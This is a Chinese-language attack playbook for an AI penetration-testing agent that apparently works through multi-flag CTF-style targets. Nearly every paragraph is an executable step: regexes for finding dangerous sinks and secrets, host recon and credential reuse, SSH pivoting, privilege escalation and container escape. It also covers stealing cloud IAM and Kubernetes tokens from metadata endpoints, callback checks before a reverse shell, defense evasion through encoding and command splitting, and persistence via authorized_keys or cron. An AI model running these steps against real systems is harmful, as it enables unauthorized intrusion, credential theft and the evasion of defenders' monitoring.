# 内网横向、云与源码审计手册（cloud_lateral_source）

本手册供 `search_docs` 按需检索，覆盖源码审计快速定位入口与危险函数链、容器/云元数据/横向服务鉴权与常见配置缺陷排查顺序。每条自成一段，可直接执行。

## 源码审计入口与 Sink 检索（source audit sinks）
路由/入口检索（`code_inspect search` regex）：`@app\.route|@router\.|app\.(get|post|put|delete)|router\.(get|post)|urlpatterns|Route\("`；鉴权链检索：`middleware|login_required|is_authenticated|require_|jwt|session|authorization|permission`。危险 Sink 正则库：命令执行 `os\.system|subprocess\.|Popen|shell_exec|system\(|exec\(|Runtime\.getRuntime|child_process`；反序列化/模板 `pickle\.loads|yaml\.load\(|unserialize\(|ObjectInputStream|render_template_string|Template\(|ejs\.render`；SQL 拼接 `SELECT.*%s|execute\(.*\+|\.format\(.*SELECT|f["']SELECT|\.raw\(`；文件读写包含 `open\(|file_get_contents|readFile|include\s*\(|require\s*\(`；SSRF/转发 `requests\.(get|post|request)|httpx\.|urllib\.|axios\.|fetch\(`。命中 Sink 用 `read_lines` 看 ±60 行确认用户可控性与过滤，再用 `python_exec` 本地复现 PoC 实证后才记 verified fact。

## 主机足迹与凭证复用矩阵（host footprint credentials）
首轮信息收集：`id; hostname; ip addr; ip route; cat /etc/hosts; ss -tlnp 2>/dev/null || netstat -tlnp; ps aux; env; sudo -l; crontab -l`。凭证挖掘 `code_inspect search` 正则 `password|passwd|secret|token|api_key|AKIA|BEGIN RSA|PRIVATE KEY`，核查 `.ssh/`、`/opt`、`/var/www`、`/app`、环境变量与 `.bash_history`；每条凭证带出处记 `fact`。内网扫描用 `python_exec` 套接字扫候选端口（22/80/443/3306/5432/6379/8080/9200），凭证 × 服务逐一复测（同密码跨主机是常态）。

## SSH 跳板与权限提升（ssh pivot privilege escalation）
SSH 跳板必须防挂死：`ssh -i <key> -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=5 <user>@<host> '<cmd>'`（BatchMode 禁交互、ConnectTimeout 5s）；查 `authorized_keys` 加钥，每跳 `sudo -l`。Linux 提权检查顺序：`sudo -l`（GTFOBins 可利用命令）→ SUID/SGID（`find / -perm -4000 -type f 2>/dev/null`）→ `getcap -r / 2>/dev/null` → 可写 cron/systemd（`/etc/crontab`、`/etc/cron.d/*`）→ 容器逃逸信号（`/var/run/docker.sock`、`/.dockerenv`、特权 `CapEff`、宿主机挂载）→ 内核 CVE 对 `uname -r`。

## 云元数据与 IAM 枚举（cloud metadata IMDSv1 IMDSv2）
AWS/通用 IMDSv1：`curl -s --max-time 3 http://169.254.169.254/latest/meta-data/iam/security-credentials/`；IMDSv2：先 `PUT /latest/api/token` 带 `X-aws-ec2-metadata-token-ttl-seconds: 21600`，再携 `X-aws-ec2-metadata-token` 访问 `/latest/meta-data/`。GCP：`curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`。云 CLI（`aws`/`gcloud`/`az`）：`aws sts get-caller-identity`、`aws s3 ls` 枚举桶。出网先用 `callback_listener` 验证（start → `curl http://<回调>` → poll）再考虑反弹。

## Kubernetes 与容器横向（k8s serviceaccount）
Pod 内部：`env | grep KUBERNETES`，读 `/var/run/secrets/kubernetes.io/serviceaccount/token` 与 `namespace`；验证权限边界：`curl -sk -H "Authorization: Bearer $TOKEN" https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT/api/v1/namespaces/$NS/secrets`；控制面可达再逐步枚举 secrets/pods/exec。容器逃逸优先级：docker.sock 挂载 → 特权容器 → 宿主机目录挂载。

## 防御规避与多 Flag 推进（evasion multi-flag）
规避：`python_exec` 循环加 `sleep` 降噪、小批量乱序；payload URL/base64/hex 编码、命令拆写（`l\s -la`）；只用现场工具（curl/python3/ssh）少上传；持久化仅限范围内（authorized_keys/cron）。多 Flag：每个已破主机/服务/云凭据立独立 `TargetNode`，拿旗标 `exploited` 后立即从新发现凭据推导下一跳；节点几轮攻不下 `rule_out` 当前打法换角度，先走别的回头再战。
